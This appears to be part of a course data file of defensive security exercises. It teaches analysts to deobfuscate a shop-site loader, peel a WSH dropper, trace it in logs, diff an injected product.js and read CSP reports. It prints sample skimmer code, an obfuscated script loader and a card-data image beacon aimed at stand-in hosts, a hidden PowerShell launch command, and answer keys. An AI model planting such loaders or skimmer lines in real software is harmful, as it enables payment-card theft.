        hints: ["Read the artifact top to bottom once before answering, and mark the lines that change control flow or carry data.", "A large array of encoded strings near the top."],
        teaches: "Finding the three parts of obfuscator-style output (the string array, the rotation and the decoder) and then what the loader does. It practices the reading's obfuscation toolbox. On the job, recognizing the generator tells you which deobfuscation approach will work.",
        primer: {
          title: "The three parts",
          points: [
            "A large array of encoded strings near the top.",
            "A function that rotates the array a set number of times at start-up.",
            "A decoder function called everywhere with an index, returning the real string.",
          ],
          example: { label: "A different loader", lines: [
            "const _0x1a = ['bG9n', ...]",
            "(function(a, n){ while(n--){ a.push(a.shift()); } })(_0x1a, 0x5)",
            "_0x2b(0x3) returns a decoded string from the rotated array",
          ] },
        },
        prompt: "A loader found in product.js on a partner's shop, shown beautified. It has the three parts of obfuscator.io output. Find them, then find what the loader does.",
        source: "product.js (beautified) · partner shop, lab copy",
        lines: [
          "function _0x2d7f() { const _0x5c = ['head', '1093644qHkQzl', 'aHR0cHM6Ly9jZG4tbWV0cmljcy1jYWNoZS5leGFtcGxlL20uanM=', 'appendChild', '2kTnRwa', 'script', 'src', '355870yXbLmF', 'createElement']; _0x2d7f = function () { return _0x5c; }; return _0x2d7f(); }",
          "(function (_0x41a2c8, _0x3b9e51) {",
          "    const _0x1f0d = _0x41a2c8();",
          "    while (!![]) {",
          "        try {",
          "            const _0x4c1e = parseInt(_0x3c2e(0x15f)) / 0x1 * (-parseInt(_0x3c2e(0x162)) / 0x2) + parseInt(_0x3c2e(0x165)) / 0x3;",
          "            if (_0x4c1e === _0x3b9e51) break; else _0x1f0d['push'](_0x1f0d['shift']());",
          "        } catch (_0x2a90) { _0x1f0d['push'](_0x1f0d['shift']()); }",
          "    }",
          "}(_0x2d7f, 0x21e6));",
          "function _0x3c2e(_0x1b7a, _0x9e02) { const _0x5c = _0x2d7f(); return _0x3c2e = function (_0x8d31, _0x2b44) { _0x8d31 = _0x8d31 - 0x15e; let _0x7f2a = _0x5c[_0x8d31]; return _0x7f2a; }, _0x3c2e(_0x1b7a, _0x9e02); }",
          "const _0x51e9 = document[_0x3c2e(0x163)](_0x3c2e(0x160));",
          "_0x51e9[_0x3c2e(0x161)] = atob(_0x3c2e(0x166));",
          "document[_0x3c2e(0x164)][_0x3c2e(0x15e)](_0x51e9);",
        ],
        notes: {
          0: "The string array, wrapped in a function that replaces itself after the first call. The odd entries like '2kTnRwa' are numbers for the rotation checksum.",
          1: "The start of the rotation IIFE. It receives the array function and a target number.",
          5: "The checksum: parseInt over some array entries. The loop stops when it equals the target 0x21e6 (here after three rotations), which is why you cannot count rotations by eye.",
          9: "The IIFE is called with the array function and the target.",
          11: "document.createElement('script'), once resolved: a new script element.",
        },
        objectives: [
          { id: "rot", type: "line", task: "Tap the line that rotates the array when the checksum does not match.", hint: "Look for push and shift together.", answer: [6, 7], why: "push(shift()) moves the first entry to the end. It runs until the parseInt checksum equals the target, so the rotation count is decided at run time." },
          { id: "off", type: "value", task: "Type the offset the decoder subtracts.", hint: "Inside _0x3c2e, the number taken away from the index.", answer: ["0x15e"], why: "_0x8d31 = _0x8d31 - 0x15e. Every call _0x3c2e(0x15e + n) reads slot n of the rotated array." },
          { id: "src", type: "line", task: "Tap the line that sets where the new script will be loaded from.", hint: "The property set from an atob() result.", answer: [12], why: "The script element's src is set to a Base64-decoded URL: the next stage's address." },
          { id: "b64", type: "value", task: "Type the array entry that hides that URL.", hint: "The only entry that is long, ends in = and has no spaces.", answer: ["aHR0cHM6Ly9jZG4tbWV0cmljcy1jYWNoZS5leGFtcGxlL20uanM="], why: "Decoded, it is https://cdn-metrics-cache.example/m.js. You can know the next stage's URL without resolving the rotation at all." },
          { id: "calls", type: "count", task: "How many lines call the decoder with a hex number (_0x3c2e(0x...)?", hint: "Count lines, not calls.", answer: 4, match: "_0x3c2e\\(0x", why: "Lines 6, 12, 13 and 14 (counting from 1). The checksum line alone has three calls. Counting decoder calls is exactly what a YARA #count condition does." },
        ],
        lesson: "Array, rotation, decoder: find the three parts first. You often do not need the rotation to get the prize: an encoded URL in the array decodes on its own.",
        fieldNote: "You meet this in a web-root scan hit or a file-integrity alert on a shop script. Resolve the array in the lab with a helper or synchrony, then hunt proxy and CSP data for the decoded host.",
      },
    ],

    // ── Reading 3: clean room ──
    "hja-r3": [
      {
        kind: "simulate",
        title: "Is This Lab Safe Enough?",
        hints: ["Run every scenario rather than only the first, and note which check changes its result from one scenario to the next.", "Isolated: no route out, or only to a fake internet inside the lab."],
        teaches: "Judging whether a proposed way of examining a sample keeps it from acting on real systems. It practices the reading's safe-handling rules: isolation, no live accounts, no network and a snapshot. On the job, this is the check before any hostile script is opened.",
        prompt: "Five ways colleagues have proposed to look at a sample. Run each through the four checks, then read the verdict.",
        checks: [
          { name: "Isolated", question: "Can nothing the sample does reach the real internet or your network?" },
          { name: "Disposable", question: "Can the machine go back to a clean snapshot in one step?" },
          { name: "Not you", question: "Is it free of your real accounts, cookies, SSO session and files?" },
          { name: "Controlled", question: "Is the sink swapped, so nothing runs to completion?" },
        ],
        scenarios: [
          { id: "chrome", label: "Open the attachment in your own Chrome with Wi-Fi switched off", detail: "\"It can't send anything if I'm offline.\"", results: ["pass", "fail", "fail", "fail"], why: ["Offline, the request fails, for now.", "Your browser profile is not a snapshot.", "Your cookies and sessions are right there, and the page may wait for the network to return.", "The page runs its own script exactly as the attacker intended."], verdict: "Unsafe. You are the victim the page was built for." },
          { id: "nodevm", label: "vm.runInNewContext on your laptop, eval swapped for console.log", detail: "\"It's a sandbox, it's in the name.\"", results: ["fail", "fail", "fail", "pass"], why: ["Your laptop is on the corporate network.", "Nothing to revert to.", "Your files and tokens are on the same machine.", "The sink is swapped, which is good practice."], verdict: "Unsafe. node:vm is not a security mechanism; one escape and the code is in your real process." },
          { id: "vmnode", label: "node peel1.js in the Linux analysis VM, sink swapped, network adapter removed, snapshot taken", detail: "The standard lab run.", results: ["pass", "pass", "pass", "pass"], why: ["No adapter, no route.", "Revert after the run.", "A lab VM holds no real identity.", "Only the decoded text is printed."], verdict: "Safe. This is the default way to unwrap a layer you cannot read." },
          { id: "wscript", label: "wscript.exe in a Windows VM with a snapshot and FakeNet-NG", detail: "\"Let's just watch it go.\"", results: ["pass", "pass", "pass", "fail"], why: ["FakeNet-NG answers every request inside the VM.", "Revert afterwards.", "A lab VM.", "The sample runs to completion: this is detonation, not peeling."], verdict: "Acceptable as a sandbox detonation for behavior, but it is not deobfuscation: you see what it did, not what it would do on another day or another host." },
          { id: "boxjs", label: "box-js in the Linux VM, no network", detail: "Emulated WSH objects record URLs, files and Run calls.", results: ["pass", "pass", "pass", "pass"], why: ["No network.", "Revert afterwards.", "A lab VM.", "ActiveX calls are emulated and logged, never performed."], verdict: "Safe, and the fastest way to list what a WSH dropper would fetch and run." },
        ],
        primer: {
          title: "The four checks",
          points: [
            "Isolated: no route out, or only to a fake internet inside the lab.",
            "Disposable: a snapshot you revert after every sample.",
            "Not you: no real identity, cookies or files on the machine.",
            "Controlled: the sink (eval, Function, document.write, Run) is replaced before anything runs.",
          ],
        },
        fieldNote: "This is the check you run before every sample in the malware lab: the analysis VM, its snapshot and its network setting. A lab that fails one check gets fixed before the sample is opened.",
      },
    ],

    // ── Reading 4: the peel ──
    "hja-r4": [
      {
        kind: "terminal",
        title: "Peel the Dropper in the Throwaway VM",
        hints: ["Start with a listing or help command to see what is available, then read the output before running the next command.", "Hash first, then read the outer layer as text."],
        teaches: "Peeling a script dropper one layer at a time in an isolated VM, saving each layer. It practices the reading's worked example from packer to payload. On the job, this is how you get from a mailed .js file to the URL and payload it fetches.",
        prompt: "remit_advice_0912.js came from a ZIP that r.santos opened on TW-LT-3307. It is in the Linux analysis VM as a .txt copy. The network adapter is removed and a snapshot is taken. Peel it layer by layer and answer each task from what you see.",
        shell: "bash",
        host: "analyst@lab-vm:~/case-0912$",
        commands: [
          { match: "ls(\\s+-[a-z]+)?", help: "ls -la                                   list the case folder", output: "total 16\ndrwxr-xr-x 2 analyst analyst 4096 Nov 17 10:21 .\ndrwxr-xr-x 6 analyst analyst 4096 Nov 17 10:14 ..\n-r--r--r-- 1 analyst analyst 2119 Nov 17 10:14 remit_advice_0912.js.txt\n-rw-r--r-- 1 analyst analyst 1369 Nov 17 10:20 strings.js" },
          { match: "sha256sum\\s+remit_advice_0912\\.js\\.txt", help: "sha256sum remit_advice_0912.js.txt       hash the sample first", output: "730209c48a5cee671f4081ccffee401072bdaf83b6a2b976fee7b2aa91e34fd5  remit_advice_0912.js.txt" },
          { match: "cat\\s+remit_advice_0912\\.js\\.txt", help: "cat remit_advice_0912.js.txt             read layer 1 as text", output: WSH_LAYER1 },
          { match: "grep\\s+-o\\s+.*this.*remit_advice_0912\\.js\\.txt", help: "grep -o 'this\\[[^]]*\\]' remit_advice_0912.js.txt   find the hidden sink", output: "this[\"e\"+\"val\"]" },
          { match: "grep\\s+eval\\s+remit_advice_0912\\.js\\.txt", help: "grep eval remit_advice_0912.js.txt       search for eval", output: "" },
          { match: "sed\\s+.*console\\.log.*>\\s*peel1\\.js", help: "sed 's/this\\[\"e\"+\"val\"\\]/console.log/' remit_advice_0912.js.txt > peel1.js   swap the sink", output: "" },
          { match: "node\\s+peel1\\.js", help: "node peel1.js                            print layer 2 (nothing else runs)", output: WSH_LAYER2 },
          { match: "node\\s+peel1\\.js\\s*>\\s*layer2\\.js", help: "node peel1.js > layer2.js                save layer 2", output: "" },
          { match: "js-beautify\\s+layer2\\.js", help: "js-beautify layer2.js                    read layer 2 beautified", output: WSH_LAYER2_PRETTY },
          { match: "grep\\s+-oE?\\s+.*https?.*layer2\\.js", help: "grep -oE 'https?://[^\"]+' layer2.js       look for URLs", output: "" },
          { match: "cat\\s+strings\\.js", help: "cat strings.js                           the helper: array + rotation only", output: WSH_STRINGS_JS },
          { match: "node\\s+strings\\.js", help: "node strings.js                          print every slot after rotation", output: WSH_STRINGS_OUT },
          { match: "cat\\s+layer3\\.js", help: "cat layer3.js                            your rewrite with real strings", output: WSH_LAYER3 },
        ],
        objectives: [
          { id: "sink", task: "A search for the word eval finds nothing. Which word did the author split in two to hide the sink?", hint: "grep -o 'this\\[[^]]*\\]' remit_advice_0912.js.txt", answer: ["eval"], why: "this[\"e\"+\"val\"] is eval through the global object. Concatenation splitting defeats a text search, not a reader." },
          { id: "junk", task: "Before reversing, layer 1 strips one junk character from q. Which character?", hint: "cat remit_advice_0912.js.txt", answer: ["^"], why: "q.replace(/\\^/g,\"\") removes every ^, then split, reverse and join restore layer 2. You could do all of it without node." },
          { id: "progid", task: "Which COM object (ProgID) does layer 2 create first, to fetch the next stage?", hint: "node strings.js", answer: ["MSXML2.XMLHTTP"], why: "Slot 0x2b, used in new ActiveXObject(_0x7d(0x2b)). A grep for http found nothing in layer 2 because every string is hex-escaped." },
          { id: "host", task: "Which host serves the next stage?", hint: "node strings.js", answer: ["files-relay.example"], why: "Slot 0x2e: https://files-relay.example/r/0912/s2.txt, passed to open() with GET." },
          { id: "run", task: "Which program does the dropper start at the end?", hint: "cat layer3.js", answer: ["powershell.exe", "powershell"], why: "WScript.Shell Run starts powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -File %TEMP%\\s2.ps1, window style 0 (hidden), without waiting." },
        ],
        primer: {
          title: "The peel, in four moves",
          points: [
            "Hash first, then read the outer layer as text.",
            "Find the sink, even when its name is split.",
            "Swap the sink for console.log and run only that layer.",
            "Resolve strings with a helper that holds the array and the rotation, never the payload.",
          ],
          example: { label: "A different sample, same move", lines: ["window[\"ev\" + \"al\"](s)  ->  console.log(s)", "(0, eval)(s)            ->  console.log(s)"] },
        },
        fieldNote: "This is the malware-analysis VM after a user opens a ZIP. The URL, the ProgIDs and the PowerShell command go straight into the trace below, the ticket and the detections.",
      },
      {
        kind: "worksheet",
        title: "Resolve a Rotated Array by Hand",
        hints: ["Each question points at specific columns of the table (\"Slot as written\", \"Entry\"). Find those columns first, then read only the rows the question names.", "push(shift()) moves the first element to the end; repeat it the number of times the IIFE runs."],
        teaches: "Resolving a rotated string array by hand to read which strings the decoder returns. It practices the reading's peeling method for obfuscator-style code. On the job, doing this once makes automated deobfuscation output trustworthy, because you know what it should produce.",
        primer: {
          title: "Rotate, then index",
          points: [
            "push(shift()) moves the first element to the end; repeat it the number of times the IIFE runs.",
            "Write the array out after each rotation.",
            "Then apply the decoder's index offset (often index minus a constant) to the rotated array.",
          ],
          example: { label: "A different array", lines: [
            "['a','b','c','d'] rotated twice becomes ['c','d','a','b']",
            "decoder(i) returns arr[i - 0x0]: decoder(1) returns 'd'",
          ] },
        },
        prompt: "A skimmer from a partner's shop stores its strings in the array below, exactly as written in the file. Its IIFE runs push(shift()) three times, and its decoder is function _0x4e(i) { return arr[i - 0x8c]; }. Rotate first, then answer.",
        caption: "The array as written in the file (before rotation)",
        columns: ["Slot as written", "Entry"],
        rows: [
          ["0", "querySelector"],
          ["1", "#pay-form"],
          ["2", "input[name=cc]"],
          ["3", "keyup"],
          ["4", "value"],
          ["5", "length"],
          ["6", "push"],
          ["7", "https://img-cdn-pixel.example/p.gif?d="],
          ["8", "Image"],
          ["9", "src"],
        ],
        questions: [
          { id: "first", q: "After three rotations, which slot as written becomes slot 0?", hint: "Three entries move from the front to the back.", answer: ["3"], why: "Slots 0, 1 and 2 move to the end, so the rotated array starts at the entry written in slot 3." },
          { id: "c8c", q: "What does _0x4e(0x8c) return?", hint: "0x8c minus 0x8c is slot 0 of the rotated array.", answer: ["keyup"], why: "Rotated slot 0 is the entry written in slot 3: keyup. The skimmer listens to every keystroke in the card field." },
          { id: "c90", q: "What does _0x4e(0x90) return? Type the host only.", hint: "0x90 - 0x8c = 4. Count four on from keyup.", answer: ["img-cdn-pixel.example"], why: "Rotated slot 4 is written slot 7: https://img-cdn-pixel.example/p.gif?d=, an image-beacon URL." },
          { id: "qs", q: "Which hex number do you pass to _0x4e to get querySelector?", hint: "querySelector moved to the end: it is rotated slot 7.", answer: ["0x93", "147"], why: "Written slot 0 becomes rotated slot 7 (10 entries, 3 rotations), and 0x8c + 7 = 0x93." },
        ],
        fieldNote: "You do this by hand when a helper is not allowed to run, for example on a production web server. On a real obfuscator.io sample, run the array and rotation in the lab instead and print the table.",
      },
    ],

    // ── Reading 5: intent ──
    "hja-r5": [
      {
        kind: "anatomy",
        title: "Anatomy of an Image Beacon",
        hints: ["Work through the record from \"Proxy transaction detail · TLS inspected\" field by field, and for each one ask what it proves on its own and what it leaves open.", "new Image().src = url sends a GET request with no visible change on the page."],
        teaches: "Reading a skimmer's image-beacon request to see what data left and where. It practices the reading's section on recovering intent: endpoints and requests. On the job, this request in proxy logs tells you which customers' card data was taken and which domain to block.",
        primer: {
          title: "A GET request as a data channel",
          points: [
            "new Image().src = url sends a GET request with no visible change on the page.",
            "The stolen data rides in the query string, often base64 of JSON.",
            "Decoding the parameter shows exactly which fields were taken.",
          ],
          example: { label: "A different beacon", lines: [
            "GET https://img-cdn.example/p.gif?d=eyJuIjoiNDExMSJ9",
            "base64 decodes to {\"n\":\"4111\"}: a card number field",
          ] },
        },
        prompt: "A decoded skimmer on a partner's product page ends with new Image().src = beacon + btoa(JSON.stringify(card)). This is the request it produces, as seen by a proxy that inspects TLS. Scan each field.",
        source: "Proxy transaction detail · TLS inspected",
        fields: [
          { key: "method", value: "GET", label: "Method", note: "An Image src is always a GET. There is no body: the data has to ride in the URL." },
          { key: "url.host", value: "cdn-metrics-cache.example", label: "Host", note: "The exfil host. Registered recently, named to look like analytics." },
          { key: "url.path", value: "/p.gif", label: "Path", note: "A 'pixel' path. The response is ignored by the script, so any 200 or even 404 will do." },
          { key: "url.query", value: "d=eyJjIjoiNDExMS4uLiIsImUiOiIwOS8yOCJ9", label: "Query", note: "Base64 of JSON. Decoded in the lab: {\"c\":\"4111...\",\"e\":\"09/28\"}. Card data in a URL ends up in every log on the way." },
          { key: "http.request.referrer", value: "https://partner-shop.example/", label: "Referer", note: "Only the shop's origin: under the default referrer policy (strict-origin-when-cross-origin) a browser sends just the origin to another site. The exact pages come from the CSP reports' document-uri, and they are product pages, where the partner embedded a card field." },
          { key: "http.request.headers.accept", value: "image/avif,image/webp,image/apng,image/svg+xml,image/*,*/*;q=0.8", label: "Accept", note: "A browser asking for an image. This is how an Image beacon looks, and why it blends with real tracking pixels." },
          { key: "http.response.status_code", value: "200", label: "Status", note: "The server answered. With a beacon, success tells you the data arrived." },
        ],
        summary: "A product page's own script sent a GET for a 'pixel' with Base64 card data in the query string to a new domain. Method, host, path and parameter name are your hunt terms.",
        fieldNote: "This lives in the proxy or secure web gateway transaction view. Pivot on the host and on the d= parameter with Base64 values across all clients, then decode a sample in the Decoder.",
      },
      {
        kind: "trace",
        title: "Follow the Dropper Through the Logs",
        hints: ["Start with the first source, \"Sysmon Event 1 · TW-LT-3307\". Keep the lead at the top in mind and compare each row with exactly what the step asks.", "Script run: process creation for wscript.exe with the .js path."],
        teaches: "Proving what a decoded dropper did on the host by finding each step in the logs. It practices the reading's link between decoded intent and evidence. On the job, this turns lab findings into a confirmed timeline on the affected laptop.",
        primer: {
          title: "Each decoded action has a record",
          points: [
            "Script run: process creation for wscript.exe with the .js path.",
            "Download: a network or proxy record to the URL you decoded.",
            "Next stage: a file write and a new process from that file.",
          ],
          example: { label: "A different dropper", lines: [
            "Decoded: fetch https://dl.example/a.dll, run with rundll32",
            "Logs: wscript.exe start, proxy GET a.dll, file create in Temp, rundll32 a.dll",
          ] },
        },
        prompt: "You decoded remit_advice_0912.js in the lab. Now prove what it did on TW-LT-3307. Each step is one log source; pick the row that answers the question.",
        lead: "r.santos opened a remittance ZIP on TW-LT-3307 at 10:06 UTC on 17 Nov. The decoded dropper fetches s2.txt from files-relay.example, saves it as %TEMP%\\s2.ps1 and starts PowerShell on it.",
        steps: [
          {
            id: "launch", ask: "Which row is the script host starting the dropper?", source: "Sysmon Event 1 · TW-LT-3307",
            columns: ["UtcTime", "Image", "ParentImage", "CommandLine"],
            rows: [
              ["2026-11-17 10:05:12", "C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe", "C:\\Windows\\explorer.exe", "\"OneDrive.exe\" /background"],
              ["2026-11-17 10:06:31", "C:\\Windows\\System32\\wscript.exe", "C:\\Windows\\explorer.exe", "\"C:\\Windows\\System32\\WScript.exe\" \"C:\\Users\\r.santos\\AppData\\Local\\Temp\\Temp1_remit_advice_0912.zip\\remit_advice_0912.js\""],
              ["2026-11-17 10:07:02", "C:\\Windows\\System32\\Taskmgr.exe", "C:\\Windows\\explorer.exe", "\"C:\\Windows\\system32\\taskmgr.exe\" /4"],
            ],
            answer: 1, why: "explorer.exe started wscript.exe on a .js under a Temp1_ folder: a double-click inside a ZIP.", learned: "10:06:31 wscript.exe ran remit_advice_0912.js from the ZIP.",
          },
          {
            id: "dns", ask: "Which lookup did the script host make?", source: "Sysmon Event 22 (DNS query) · TW-LT-3307",
            columns: ["UtcTime", "Image", "QueryName", "QueryResults"],
            rows: [
              ["2026-11-17 10:06:31", "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "portal.tidewater.example", "::ffff:10.20.4.30;"],
              ["2026-11-17 10:06:32", "C:\\Windows\\System32\\wscript.exe", "files-relay.example", "::ffff:198.51.100.73;"],
              ["2026-11-17 10:06:40", "C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe", "g.live.com", "::ffff:203.0.113.18;"],
            ],
            answer: 1, why: "The Image is wscript.exe and the name is the host from the decoded string array.", learned: "files-relay.example resolved to 198.51.100.73 for wscript.exe (Sysmon writes IPv4 answers as ::ffff:).",
          },
          {
            id: "proxy", ask: "Which request fetched the next stage?", source: "Proxy access log · 10.20.31.77 (TW-LT-3307)",
            columns: ["time", "method", "url", "status", "bytes", "user agent"],
            rows: [
              ["2026-11-17 10:06:31", "GET", "https://portal.tidewater.example/", "200", "18422", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"],
              ["2026-11-17 10:06:33", "GET", "https://files-relay.example/r/0912/s2.txt", "200", "5310", "Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 10.0; Win64; x64; Trident/7.0)"],
              ["2026-11-17 10:06:40", "GET", "https://g.live.com/odclientsettings/Prod", "200", "912", "Microsoft SkyDriveSync 24.211.1020.0001 ship; Windows NT 10.0 (22631)"],
            ],
            answer: 1, why: "The exact URL from slot 0x2e, with an old Internet Explorer user agent: MSXML2.XMLHTTP uses the WinINet stack, not a browser.", learned: "s2.txt (5,310 bytes) was downloaded with a WinINet user agent.",
          },
          {
            id: "file", ask: "Where did the next stage land on disk?", source: "Sysmon Event 11 (FileCreate) · TW-LT-3307",
            columns: ["UtcTime", "Image", "TargetFilename"],
            rows: [
              ["2026-11-17 10:06:33", "C:\\Windows\\System32\\wscript.exe", "C:\\Users\\r.santos\\AppData\\Local\\Temp\\s2.ps1"],
              ["2026-11-17 10:06:41", "C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe", "C:\\Users\\r.santos\\AppData\\Local\\Microsoft\\OneDrive\\logs\\Personal\\SyncDiagnostics.log"],
            ],
            answer: 0, why: "ADODB.Stream SaveToFile writes through wscript.exe, so the file-create event names wscript.exe as the writer.", learned: "%TEMP%\\s2.ps1 written by wscript.exe.",
          },
          {
            id: "shell", ask: "Which row runs the saved stage?", source: "Sysmon Event 1 · TW-LT-3307",
            columns: ["UtcTime", "Image", "ParentImage", "CommandLine"],
            rows: [
              ["2026-11-17 10:06:34", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "C:\\Windows\\System32\\wscript.exe", "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File \"C:\\Users\\r.santos\\AppData\\Local\\Temp\\s2.ps1\""],
              ["2026-11-17 10:07:02", "C:\\Windows\\System32\\Taskmgr.exe", "C:\\Windows\\explorer.exe", "\"C:\\Windows\\system32\\taskmgr.exe\" /4"],
            ],
            answer: 0, why: "The command line is the decoded slot 0x3c plus the saved path, under wscript.exe.", learned: "powershell.exe ran s2.ps1 hidden, parent wscript.exe: isolate TW-LT-3307.",
          },
        ],
        fieldNote: "This is the pivot from a lab decode back into the SIEM: Sysmon 1, 22 and 11 on the host and the proxy log for its IP. Every decoded string should be found once in telemetry, or you explain why not.",
      },
    ],

    // ── Reading 6: detections ──
    "hja-r6": [
      {
        kind: "spotdiff",
        title: "Find the Injected Lines",
        hints: ["Compare the two copies line by line, and for each difference ask whether it changes what runs, where it runs, or who controls it.", "Changes that add a request, read form fields or decode text change behavior."],
        teaches: "Comparing a served script with its last signed release to find lines that change behavior. It practices the reading's detection section and the skimmer example. On the job, this is how a web-skimming case is confirmed and scoped.",
        primer: {
          title: "Behavior changes versus noise",
          points: [
            "Changes that add a request, read form fields or decode text change behavior.",
            "Whitespace, comments and version strings do not.",
            "One injected line can be minified into an existing line, so read whole lines.",
          ],
          example: { label: "A different diff", lines: [
            "Release: submitForm(data)",
            "Served: submitForm(data); new Image().src='//x.example/p?d='+btoa(data)",
            "The added beacon is the injection",
          ] },
        },
        prompt: "Left: product.js from the partner's last signed release. Right: the copy the web server is serving now. Find every line that changes what the script does. Some differences are harmless; they will tell you why.",
        goodTitle: "product.js · release 4.12.0 (from the build server)",
        suspectTitle: "product.js · served by web02 now",
        good: [
          "// product.js 4.12.0 build 2026-11-02",
          "import { addToCart } from \"./cart.js\";",
          "const buy = document.querySelector(\"#buy-now\");",
          "buy.addEventListener(\"click\", () => addToCart(buy.dataset.sku));",
          "const card = document.querySelector(\"#quick-pay input[name=cc]\");",
          "card.addEventListener(\"blur\", () => validateLuhn(card.value));",
          "export function validateLuhn(n) { /* checksum only */ return luhn(n); }",
          "",
        ],
        suspect: [
          "// product.js 4.12.0 build 2026-11-09",
          "import { addToCart } from \"./cart.js\";",
          "const buy = document.querySelector(\"#buy-now\");",
          "buy.addEventListener(\"click\", () => addToCart(buy.dataset.sku));",
          "const card = document.querySelector(\"#quick-pay input[name=cc]\");",
          "card.addEventListener(\"blur\", () => { validateLuhn(card.value); window._q = (window._q || []).concat(card.value); });",
          "export function validateLuhn(n) { /* checksum only */ return luhn(n); }",
          ";(function(){var s=document.createElement(\"script\");s.src=atob(\"aHR0cHM6Ly9jZG4tbWV0cmljcy1jYWNoZS5leGFtcGxlL20uanM=\");document.head.appendChild(s)})();",
        ],
        diffs: [
          { line: 5, why: "The blur handler now also copies the card number into a global array, window._q, where another script can read it." },
          { line: 7, why: "An appended loader: it decodes https://cdn-metrics-cache.example/m.js and adds it to the page as a script. That is the next stage, and the reader of window._q." },
        ],
        decoys: [
          { line: 0, why: "Only the build date in a comment changed. Harmless, though a changed date with an unchanged version number is itself a hint someone edited the file by hand." },
        ],
        lesson: "Compare served files with the signed release, line by line. Skimmers are small: one changed handler and one appended loader are enough to take every card typed on the page.",
        hud: "Tap each line that changes what the script does",
        winTitle: "Both injected lines found",
        fieldNote: "This is a file-integrity alert on the web root: diff the served file against the build artifact. The decoded loader URL goes to the proxy, CSP and YARA rules.",
      },
      {
        kind: "reader",
        title: "Read the CSP Reports",
        hints: ["Read the artifact top to bottom once before answering, and mark the lines that change control flow or carry data.", "document-uri: the page where it happened."],
        teaches: "Reading raw Content-Security-Policy violation reports to find a script sending data where it should not. It practices the reading's detection section on CSP reporting. On the job, these reports are often the first and only signal of client-side injection.",
        primer: {
          title: "Fields in a CSP report",
          points: [
            "document-uri: the page where it happened.",
            "violated-directive or effective-directive: which rule was broken, such as connect-src or img-src.",
            "blocked-uri: the destination the browser refused, often the attacker's collector.",
          ],
          example: { label: "A different report", lines: [
            "document-uri: /checkout  effective-directive: img-src",
            "blocked-uri: https://stats-pixel.example",
            "Reading: the checkout page tried to send an image request to an unknown host",
          ] },
        },
        prompt: "The partner turned on Content-Security-Policy reporting for its shop. These are the raw reports its collector stored this morning, one JSON object per line. Read them.",
        source: "csp-reports.jsonl · partner-shop.example collector",
        lines: [
          "{\"csp-report\":{\"document-uri\":\"https://partner-shop.example/product/tent-3p\",\"referrer\":\"\",\"violated-directive\":\"script-src-elem\",\"effective-directive\":\"script-src-elem\",\"blocked-uri\":\"chrome-extension\",\"disposition\":\"enforce\",\"status-code\":200}}",
          "{\"csp-report\":{\"document-uri\":\"https://partner-shop.example/product/kayak-touring-14\",\"referrer\":\"https://www.example.com/\",\"violated-directive\":\"script-src-elem\",\"effective-directive\":\"script-src-elem\",\"blocked-uri\":\"https://cdn-metrics-cache.example/m.js\",\"disposition\":\"enforce\",\"status-code\":200,\"source-file\":\"https://partner-shop.example/js/product.js\",\"line-number\":8}}",
          "{\"csp-report\":{\"document-uri\":\"https://partner-shop.example/cart\",\"referrer\":\"\",\"violated-directive\":\"style-src-elem\",\"effective-directive\":\"style-src-elem\",\"blocked-uri\":\"inline\",\"disposition\":\"report\",\"status-code\":200}}",
          "{\"csp-report\":{\"document-uri\":\"https://partner-shop.example/product/boots-alpine\",\"referrer\":\"\",\"violated-directive\":\"script-src-elem\",\"effective-directive\":\"script-src-elem\",\"blocked-uri\":\"https://cdn-metrics-cache.example/m.js\",\"disposition\":\"enforce\",\"status-code\":200,\"source-file\":\"https://partner-shop.example/js/product.js\",\"line-number\":8}}",
          "{\"csp-report\":{\"document-uri\":\"https://partner-shop.example/product/stove-camp-2\",\"referrer\":\"https://partner-shop.example/category/cooking\",\"violated-directive\":\"script-src-elem\",\"effective-directive\":\"script-src-elem\",\"blocked-uri\":\"https://cdn-metrics-cache.example/m.js\",\"disposition\":\"enforce\",\"status-code\":200,\"source-file\":\"https://partner-shop.example/js/product.js\",\"line-number\":8}}",
          "{\"csp-report\":{\"document-uri\":\"https://partner-shop.example/product/tent-3p\",\"referrer\":\"\",\"violated-directive\":\"img-src\",\"effective-directive\":\"img-src\",\"blocked-uri\":\"https://img.partner-reviews.example/a/77.png\",\"disposition\":\"report\",\"status-code\":200}}",
        ],
        notes: {
          0: "A browser extension trying to inject a script. Common noise in CSP reports: it comes from the shopper's own browser, not from your site.",
          2: "An inline style blocked in report-only mode. A tidy-up item for the developers, not an attack.",
          5: "An image from a reviews service that is not in img-src, in report-only mode. Probably a missing allowlist entry.",
        },
        objectives: [
          { id: "first", type: "line", task: "Tap the first report that names the skimmer's loader URL.", hint: "blocked-uri ending in /m.js.", answer: [1], why: "The browser refused to load https://cdn-metrics-cache.example/m.js, and the report even names the injecting file and line: product.js line 8." },
          { id: "dir", type: "value", task: "Type the directive that blocked the loader script.", hint: "effective-directive on those lines.", answer: ["script-src-elem"], why: "script-src-elem covers script elements. Because disposition is enforce, those shoppers' browsers never ran the stage-2 script." },
          { id: "count", type: "count", task: "How many reports name cdn-metrics-cache.example in any form?", hint: "Count the lines that contain that host.", answer: 3, match: "cdn-metrics-cache\\.example", why: "Three blocked script loads, on three different product pages. Each is one shopper's browser hitting the policy, and every one blames product.js line 8." },
          { id: "file", type: "value", task: "Type the source file the reports blame.", hint: "source-file on the skimmer lines.", answer: ["https://partner-shop.example/js/product.js"], why: "CSP tells you where on your own site the attempt came from: the changed product.js." },
        ],
        lesson: "CSP reports are your view into shoppers' browsers. Enforce mode both blocks the skimmer and tells you, from every visitor, which host it tried and which of your files tried it.",
        fieldNote: "These land in the shop's CSP report collector or the web team's logging pipeline. Route reports for script-src and connect-src violations to the SOC, and alert on any new blocked host.",
      },
    ],
  },
};
